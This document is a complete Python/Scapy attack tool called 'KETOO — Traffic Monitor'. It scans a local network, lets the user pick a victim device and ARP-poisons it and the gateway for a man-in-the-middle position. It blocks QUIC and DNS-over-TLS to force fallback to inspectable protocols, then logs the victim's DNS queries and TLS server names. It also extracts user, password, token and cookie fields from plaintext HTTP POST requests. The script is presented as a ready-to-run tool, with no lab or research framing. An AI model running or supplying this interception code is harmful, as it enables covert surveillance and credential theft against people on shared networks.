#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import os, re, sys, time, socket, subprocess, threading, atexit, signal
import urllib.request

try:
    from scapy.all import (ARP, Ether, sendp, srp, sniff, DNSQR,
                           IP, TCP, UDP, ICMP, Raw, conf, get_if_addr, IPv6)
except ImportError:
    print("[!] Missing Scapy -> pip install scapy")
    sys.exit(1)


class C:
    R = "\033[91m"; G = "\033[92m"; Y = "\033[93m"
    B = "\033[94m"; M = "\033[95m"; DIM = "\033[90m"; W = "\033[0m"


BANNER = C.R + r"""
██╗  ██╗███████╗████████╗ ██████╗  ██████╗
██║ ██╔╝██╔════╝╚══██╔══╝██╔═══██╗██╔═══██╗
█████╔╝ █████╗     ██║   ██║   ██║██║   ██║
██╔═██╗ ██╔══╝     ██║   ██║   ██║██║   ██║
██║  ██╗███████╗   ██║   ╚██████╔╝╚██████╔╝
╚═╝  ╚═╝╚══════╝   ╚═╝    ╚═════╝  ╚═════╝
""" + C.W + C.G + "      >>>  KETOO — Traffic Monitor v1.1  <<<\n" + C.W


OUI = {
    "08:00:27": "VirtualBox", "00:0C:29": "VMware", "00:50:56": "VMware",
    "B8:27:EB": "Raspberry Pi", "DC:A6:32": "Raspberry Pi",
    "AC:DE:48": "Apple", "00:1B:63": "Apple", "A4:83:E7": "Apple",
    "F0:18:98": "Apple", "00:16:EA": "Apple",
    "FC:F1:36": "Samsung", "00:16:32": "Samsung",
    "A0:36:9F": "Intel", "D4:3A:E9": "Intel",
    "00:25:22": "Gigabyte", "40:B0:76": "ASUS",
    "C8:D7:19": "Huawei", "38:A4:ED": "Xiaomi", "64:09:80": "Xiaomi",
    "50:2B:73": "TP-Link", "A4:2B:B0": "TP-Link", "C8:3A:35": "Tenda",
    "00:17:9A": "D-Link", "00:E0:4C": "Realtek",
}

VENDOR_CACHE = {}
API_OK = True


def get_vendor(mac):
    global API_OK
    prefix = mac[:8].upper()
    if prefix in VENDOR_CACHE:
        return VENDOR_CACHE[prefix]
    v = OUI.get(prefix)
    if not v and API_OK:
        try:
            req = urllib.request.Request(
                "https://api.macvendors.com/" + prefix,
                headers={"User-Agent": "curl/8.0"},
            )
            with urllib.request.urlopen(req, timeout=3) as resp:
                v = resp.read().decode(errors="replace").strip() or "Unknown"
        except Exception:
            API_OK = False
            v = "Unknown"
        time.sleep(1.0)
    VENDOR_CACHE[prefix] = v or "Unknown"
    return VENDOR_CACHE[prefix]


def get_hostname(ip):
    try:
        old = socket.getdefaulttimeout()
        socket.setdefaulttimeout(1.5)
        name = socket.gethostbyaddr(ip)[0]
        socket.setdefaulttimeout(old)
        return name
    except Exception:
        return ""


def guess_os(ip, hostname=""):
    h = (hostname or "").lower()
    if "android" in h:
        return "Android"
    if "iphone" in h or "ipad" in h:
        return "iOS"
    if h.startswith("desktop-") or "windows" in h:
        return "Windows"
    if "macbook" in h:
        return "macOS"
    try:
        out = subprocess.run(
            ["ping", "-c", "1", "-W", "1", ip],
            capture_output=True, text=True, timeout=3,
        ).stdout
        m = re.search(r"ttl[=:](\d+)", out, re.I)
        if m:
            return "Windows (TTL)" if int(m.group(1)) > 64 else "Linux/Unix (TTL)"
    except Exception:
        pass
    return "Unknown"


PHONES = ("apple", "samsung", "xiaomi", "huawei", "oppo", "vivo",
          "oneplus", "google", "honor", "realme", "motorola", "nokia")
ROUTERS = ("tp-link", "tenda", "d-link", "netgear", "linksys",
           "mikrotik", "zte", "tplink")
VMS = ("vmware", "virtualbox", "qemu", "parallels")
PCS = ("intel", "realtek", "gigabyte", "msi", "asus", "asrock",
       "dell", "lenovo", "hp ", "acer")


def device_type(vendor, hostname="", is_gateway=False):
    v = (vendor or "").lower()
    h = (hostname or "").lower()
    if is_gateway:
        return "Router/Gateway"
    if "android" in h:
        return "Android Phone"
    if "iphone" in h:
        return "iPhone"
    if h.startswith("desktop-"):
        return "Windows PC"
    if any(k in v for k in VMS):
        return "Virtual Machine"
    if any(k in v for k in PHONES):
        return "Smartphone"
    if any(k in v for k in ROUTERS):
        return "Router/IoT"
    if any(k in v for k in PCS):
        return "PC/Laptop"
    return "Unknown"


def scan_network():
    my_ip = get_if_addr(conf.iface)
    subnet = ".".join(my_ip.split(".")[:3]) + ".0/24"
    print(f"[*] Interface : {conf.iface}")
    print(f"[*] Your IP   : {my_ip}")
    print(f"[*] Scanning  : {subnet}")
    ans, _ = srp(
        Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=subnet),
        timeout=3, verbose=False,
    )
    return [{"ip": r.psrc, "mac": r.hwsrc} for _, r in ans], my_ip


def show_devices(clients, my_ip):
    gateway = get_gateway()
    print(f"\n{C.Y} #  {'IP':<16}{'MAC':<20}{'Vendor':<18}{'Device Type':<22}OS (guess){C.W}")
    print(C.DIM + "-" * 95 + C.W)
    for i, c in enumerate(clients, 1):
        ip, mac = c["ip"], c["mac"]
        vendor = get_vendor(mac)
        hostname = get_hostname(ip)
        dtype = device_type(vendor, hostname, is_gateway=(ip == gateway))
        tag = ""
        if ip == my_ip:
            tag = f"  {C.G}<-- YOU{C.W}"
        elif ip == gateway:
            tag = f"  {C.R}<-- GATEWAY{C.W}"
        extra = f"  ({hostname})" if hostname else ""
        print(f" {i:<2} {ip:<16}{mac:<20}{vendor:<18}"
              f"{dtype + extra:<22}{guess_os(ip, hostname)}{tag}")
    print(C.DIM + "-" * 95 + C.W)


def pick_device(clients):
    n = input(f"\n{C.G}[?]{C.W} Select target device number: ").strip()
    try:
        return clients[int(n) - 1]["ip"]
    except Exception:
        print(f"{C.R}[!] Invalid choice{C.W}")
        return None


def get_gateway():
    try:
        out = subprocess.check_output(["ip", "route", "show", "default"]).decode()
        m = re.search(r"via (\d+\.\d+\.\d+\.\d+)", out)
        return m.group(1) if m else None
    except Exception:
        return None


STATE = {"last_pkt": time.time(), "count": 0}


def get_mac(ip, retries=3):
    for _ in range(retries):
        ans, _ = srp(
            Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
            timeout=2, verbose=False,
        )
        if ans:
            return ans[0][1].hwsrc
        time.sleep(0.5)
    return None


def spoof_arp(target_ip, target_mac, fake_src):
    sendp(
        Ether(dst=target_mac)
        / ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=fake_src),
        verbose=False,
    )


def restore(target_ip, target_mac, real_ip, real_mac):
    sendp(
        Ether(dst=target_mac)
        / ARP(op=2, pdst=target_ip, hwdst=target_mac,
              psrc=real_ip, hwsrc=real_mac),
        count=5, verbose=False,
    )


_SYSCTLS = [
    ("net.ipv4.ip_forward", "1"),
    ("net.ipv4.conf.all.send_redirects", "0"),
    ("net.ipv4.conf.default.send_redirects", "0"),
    ("net.ipv4.conf.all.accept_redirects", "0"),
    ("net.ipv4.conf.default.accept_redirects", "0"),
    ("net.ipv4.conf.all.rp_filter", "0"),
    ("net.ipv4.conf.default.rp_filter", "0"),
]


def harden():
    print(f"{C.G}[+] Disabling ICMP redirects + reverse-path filter{C.W}")
    for k, v in _SYSCTLS:
        try:
            subprocess.run(["sysctl", "-w", f"{k}={v}"],
                           check=False, capture_output=True)
        except Exception:
            pass


def unharden():
    for k, _ in _SYSCTLS:
        try:
            if k == "net.ipv4.ip_forward":
                subprocess.run(["sysctl", "-w", "net.ipv4.ip_forward=0"],
                               capture_output=True)
            elif "send_redirects" in k or "accept_redirects" in k:
                subprocess.run(["sysctl", "-w", f"{k}=1"], capture_output=True)
            elif "rp_filter" in k:
                subprocess.run(["sysctl", "-w", f"{k}=1"], capture_output=True)
        except Exception:
            pass


def add_quic_block():
    rules = [
        ["iptables", "-I", "FORWARD", "-p", "udp", "--dport", "443", "-j", "DROP"],
        ["iptables", "-I", "FORWARD", "-p", "udp", "--sport", "443", "-j", "DROP"],
        ["iptables", "-I", "FORWARD", "-p", "tcp", "--dport", "853", "-j", "DROP"],
    ]
    ok = True
    for r in rules:
        try:
            subprocess.run(r, check=True, capture_output=True)
        except Exception:
            ok = False
    if ok:
        print(f"{C.G}[+] QUIC (UDP/443) + DoT (853) blocked{C.W}")


def remove_quic_block():
    for r in [
        ["iptables", "-D", "FORWARD", "-p", "udp", "--dport", "443", "-j", "DROP"],
        ["iptables", "-D", "FORWARD", "-p", "udp", "--sport", "443", "-j", "DROP"],
        ["iptables", "-D", "FORWARD", "-p", "tcp", "--dport", "853", "-j", "DROP"],
    ]:
        try:
            subprocess.run(r, capture_output=True)
        except Exception:
            pass


def burst_poison(target_ip, t_mac, gateway, g_mac, rounds=10):
    for _ in range(rounds):
        spoof_arp(target_ip, t_mac, gateway)
        spoof_arp(gateway, g_mac, target_ip)
        time.sleep(0.1)


def start_arp(target_ip, block_quic=True, stop_event=None):
    gateway = get_gateway()
    if not gateway:
        gateway = input("[?] Enter gateway (router) IP: ").strip()

    if target_ip == gateway:
        print(f"{C.R}[!] Target is the gateway itself — pick another device{C.W}")
        return None

    t_mac = get_mac(target_ip)
    g_mac = get_mac(gateway)
    if not t_mac or not g_mac:
        print(f"{C.R}[!] Target or gateway unreachable (MAC resolution failed){C.W}")
        print(f"{C.Y}    Tip: if the target has a randomized MAC, scan again.{C.W}")
        return None

    harden()
    print(f"{C.G}[+] ARP poisoning active : {target_ip} <-> {gateway}{C.W}")
    if block_quic:
        add_quic_block()

    stop = stop_event or threading.Event()
    called = {"v": False}

    def loop():
        while not stop.is_set():
            spoof_arp(target_ip, t_mac, gateway)
            spoof_arp(gateway, g_mac, target_ip)
            time.sleep(0.4)

    def passive_arp(pkt):
        if stop.is_set():
            return
        try:
            if ARP in pkt and pkt[ARP].op == 1:
                who = pkt[ARP].psrc
                if who == target_ip:
                    spoof_arp(target_ip, t_mac, gateway)
                elif who == gateway:
                    spoof_arp(gateway, g_mac, target_ip)
        except Exception:
            pass

    def watchdog():
        while not stop.is_set():
            time.sleep(8)
            idle = time.time() - STATE["last_pkt"]
            if idle > 8 and not stop.is_set():
                print(f"{C.Y}[!] No traffic for {int(idle)}s -> re-poisoning ...{C.W}")
                burst_poison(target_ip, t_mac, gateway, g_mac)

    def heartbeat():
        while not stop.is_set():
            time.sleep(10)
            idle = int(time.time() - STATE["last_pkt"])
            print(f"{C.DIM}    [hb] packets: {STATE['count']} | last: {idle}s ago{C.W}")

    threading.Thread(target=loop, daemon=True).start()
    threading.Thread(
        target=lambda: sniff(
            filter="arp", prn=passive_arp, store=False,
            stop_filter=lambda _: stop.is_set(),
        ),
        daemon=True,
    ).start()
    threading.Thread(target=watchdog, daemon=True).start()
    threading.Thread(target=heartbeat, daemon=True).start()

    burst_poison(target_ip, t_mac, gateway, g_mac)

    def stopper():
        if called["v"]:
            return
        called["v"] = True
        stop.set()
        time.sleep(2.5)
        restore(target_ip, t_mac, gateway, g_mac)
        restore(gateway, g_mac, target_ip, t_mac)
        unharden()
        remove_quic_block()

    return stopper


def extract_sni(pkt):
    if TCP not in pkt or Raw not in pkt:
        return None
    try:
        data = bytes(pkt[Raw].load)
        if len(data) < 50 or data[0] != 0x16:
            return None
        pos = 5
        if data[pos] != 0x01:
            return None
        pos += 4 + 2 + 32
        sid = data[pos]
        pos += 1 + sid
        cs = int.from_bytes(data[pos:pos + 2], "big")
        pos += 2 + cs
        cm = data[pos]
        pos += 1 + cm
        ext = int.from_bytes(data[pos:pos + 2], "big")
        pos += 2
        end = pos + ext
        while pos < end - 4:
            etype = int.from_bytes(data[pos:pos + 2], "big")
            elen = int.from_bytes(data[pos + 2:pos + 4], "big")
            pos += 4
            if etype == 0:
                n = int.from_bytes(data[pos + 3:pos + 5], "big")
                return data[pos + 5:pos + 5 + n].decode(errors="replace")
            pos += elen
    except Exception:
        return None
    return None


SEEN = {}
SEEN_LOCK = threading.Lock()
DEDUP_WINDOW = 15


def should_show(key):
    now = time.time()
    with SEEN_LOCK:
        if len(SEEN) > 5000:
            cutoff = now - 60
            for k in [k for k, v in SEEN.items() if v["last_shown"] < cutoff]:
                del SEEN[k]
        entry = SEEN.get(key)
        if entry and now - entry["last_shown"] < DEDUP_WINDOW:
            entry["hidden"] += 1
            return False, 0
        hidden = entry["hidden"] if entry else 0
        SEEN[key] = {"last_shown": now, "hidden": 0}
        return True, hidden


CRED_WORDS = ("user", "uname", "login", "email", "mail", "pass", "auth",
              "token", "session", "cookie")


def start_traffic_sniffer(target_ip, stop_event):
    def classify(pkt):
        if IP in pkt:
            src, dst = pkt[IP].src, pkt[IP].dst
            fam = "v4"
        elif IPv6 in pkt:
            src, dst = pkt[IPv6].src, pkt[IPv6].dst
            fam = "v6"
        else:
            return None

        proto = None
        detail = ""
        color = C.W

        if TCP in pkt:
            proto = "TCP"
            dport, sport = pkt[TCP].dport, pkt[TCP].sport
            tag_map = {80: "HTTP", 443: "HTTPS", 22: "SSH", 53: "TCP-DNS",
                       853: "DoT", 8080: "HTTP-alt"}
            if dport in tag_map:
                port, arrow = dport, "↑"
            elif sport in tag_map:
                port, arrow = sport, "↓"
            else:
                port, arrow = None, ""
            port_tag = f" [{tag_map[port]} {arrow}]" if port else ""
            detail = f"{sport}->{dport}{port_tag}"

            flags = int(pkt[TCP].flags)
            if flags & 0x02 and not (flags & 0x10):
                detail += " SYN"

            if dport == 443:
                sni = extract_sni(pkt)
                if sni:
                    detail += f"  SNI={sni}"
                    color = C.G

            if dport in (80, 8080) and Raw in pkt:
                try:
                    payload = pkt[Raw].load.decode(errors="replace")
                    first = payload.split("\r\n", 1)[0]
                    if first.startswith(("GET", "POST", "HEAD", "PUT", "DELETE")):
                        detail += f"  {first[:80]}"
                        color = C.G if first.startswith("GET") else C.M
                        if first.startswith("POST") and "\r\n\r\n" in payload:
                            body = payload.split("\r\n\r\n", 1)[1]
                            hits = [f for f in re.split(r"[&\n]", body)
                                    if any(w in f.lower() for w in CRED_WORDS)]
                            if hits:
                                detail += ("  " + C.Y + "[CREDS] "
                                           + " | ".join(hits[:3]) + C.W)
                except Exception:
                    pass

        elif UDP in pkt:
            proto = "UDP"
            dport, sport = pkt[UDP].dport, pkt[UDP].sport
            detail = f"{sport}->{dport}"
            if 53 in (dport, sport) and DNSQR in pkt:
                try:
                    q = pkt[DNSQR].qname.decode(errors="replace").rstrip(".")
                    kind = "resp" if sport == 53 else "query"
                    detail = f"DNS {kind} q={q}"
                    color = C.B
                except Exception:
                    pass
            elif 443 in (dport, sport):
                detail += " [QUIC]"
                color = C.DIM
            elif 853 in (dport, sport):
                detail += " [DoT]"
                color = C.Y

        elif ICMP in pkt:
            proto = "ICMP"
            detail = f"type={pkt[ICMP].type}"
            color = C.DIM
        else:
            return None

        return fam, proto, src, dst, detail, color

    def show(pkt):
        try:
            res = classify(pkt)
            if not res:
                return
            fam, proto, src, dst, detail, color = res
            STATE["last_pkt"] = time.time()
            STATE["count"] += 1

            key = (fam, proto, src, dst, detail)
            ok, hidden = should_show(key)
            if not ok:
                return
            suffix = (f"  {C.DIM}(+{hidden} more){C.W}" if hidden else "")

            ts = time.strftime("%H:%M:%S")
            tag = f"[{fam}/{proto}]"
            print(f"{C.DIM}{ts}{C.W}  {color}{tag:<10}{C.W} "
                  f"{src:<16} -> {dst:<16} {detail}{suffix}")
        except Exception:
            pass

    def run():
        bpf = f"ip host {target_ip}"
        try:
            sniff(filter=bpf, prn=show, store=False,
                  stop_filter=lambda _: stop_event.is_set())
        except Exception as e:
            print(f"{C.R}[!] sniffer error: {e}{C.W}")

    threading.Thread(target=run, daemon=True).start()


def monitor_mode():
    print(f"\n{C.B}═══════════  KETOO — TRAFFIC MONITOR  ═══════════{C.W}")
    with SEEN_LOCK:
        SEEN.clear()
    STATE["last_pkt"] = time.time()
    STATE["count"] = 0

    print("[*] Phase 1 : Scanning network ...")
    clients, my_ip = scan_network()
    if not clients:
        print(f"{C.R}[!] No devices found{C.W}")
        return
    show_devices(clients, my_ip)
    target = pick_device(clients)
    if not target:
        return

    stop_event = threading.Event()

    print("\n[*] Phase 2 : ARP poisoning + hardening ...")
    stop_arp = start_arp(target, stop_event=stop_event)
    if not stop_arp:
        return

    atexit.register(stop_arp)

    print("[*] Phase 3 : Starting traffic feed ...")
    start_traffic_sniffer(target, stop_event)

    print(f"\n{C.G}{'═' * 60}{C.W}")
    print(f"{C.G}  MONITORING {target}{C.W}")
    print(f"{C.DIM}    Press CTRL+C to stop & restore.{C.W}")
    print(f"{C.G}{'═' * 60}{C.W}\n")

    try:
        while not stop_event.is_set():
            time.sleep(1)
    except KeyboardInterrupt:
        pass
    finally:
        print(f"\n{C.Y}[*] Restoring network ...{C.W}")
        stop_arp()
        print(f"{C.G}[+] Done.{C.W}")


def main():
    if os.name != "posix" or (hasattr(os, "geteuid") and os.geteuid() != 0):
        print(f"{C.R}[!] Run as root:  sudo venv/bin/python ketoo.py{C.W}")
        sys.exit(1)

    signal.signal(signal.SIGTERM, lambda *_: sys.exit(0))

    os.system("clear")
    print(BANNER)
    while True:
        print(f"""{C.B}══════════════════════════════════════════════{C.W}
  {C.G}[1]{C.W} Monitor
  {C.G}[2]{C.W} Exit
{C.B}══════════════════════════════════════════════{C.W}""")
        ch = input(f"{C.R}root@ketoo{C.W}:{C.B}~{C.W}$ ").strip()
        if ch == "1":
            monitor_mode()
        elif ch in ("2", "exit", "quit"):
            print("Bye")
            break
        else:
            print(f"{C.R}[!] Invalid choice{C.W}")


if __name__ == "__main__":
    main()
